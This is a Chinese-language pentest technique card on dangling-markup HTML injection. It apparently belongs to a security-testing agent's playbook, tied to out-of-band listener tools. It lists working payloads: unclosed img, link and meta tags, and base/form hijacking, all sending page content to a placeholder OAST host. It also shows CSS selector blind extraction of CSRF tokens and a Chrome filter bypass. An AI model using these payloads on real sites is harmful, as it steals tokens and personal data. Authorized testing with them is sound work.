# 悬垂标记（Dangling Markup）窃取与链式利用卡片

> 当存在 HTML 注入但严格的 CSP 或标签过滤阻止 `<script>` 与事件处理器执行时，利用未闭合的属性引号吞并页面后续敏感内容（CSRF Token、API Key、用户 PII），通过外带标签发送至受控监听端。

## 1. 适用前提

- 输入点允许写入 `<img`、`<link`、`<form`、`<textarea`、`<base` 等标签，但 `<script>` / `onload` 被拦截或被 `script-src` 阻断；
- 注入点**上方或下方**页面源码中紧跟着敏感字段（如 `<input type="hidden" name="csrf_token" value="...">`、内联 JSON、邮箱/手机号）。

## 2. 常见载荷与外带渠道（结合 `listener_start` / `oast_token`）

1. **未闭合属性吞并（至下一个同类型引号）**：
   - `<img src="https://<oast_token>/leak?d=`
   - `<link rel="stylesheet" href="https://<oast_token>/leak?`
2. **`<base>` + `<form>` 劫持表单提交**：
   - `<base href="https://<oast_token>/">` 或 `<form action="https://<oast_token>/"><button>Submit</button>`（无需脚本，用户点击即把表单全部隐藏字段提交到外域）
3. **`<meta http-equiv="refresh">` / CSS 选择器盲注**：
   - `<meta http-equiv="refresh" content="0; url=https://<oast_token>/?`
   - 若仅允许 `<style>`，使用属性选择器逐字节探测 `input[name="csrf"][value^="a"]{background:url(https://<oast_token>/a)}`

## 3. 链式放大与判定标准

- Chrome 对 URL 中同时出现 `<` 与 `\n` 的 `<img>` 请求有拦截，优先用 `<form action=...>`、`<base>`、CSS 属性盲注或 `<meta>` 绕过（[csp-bypass-test.md](csp-bypass-test.md)）。
- 必须实证成功外带页面敏感 Token/PII 并可结合 [csrf-test.md](csrf-test.md) 或 [idor-test.md](idor-test.md) 完成跨站操作才按有效危害交付。
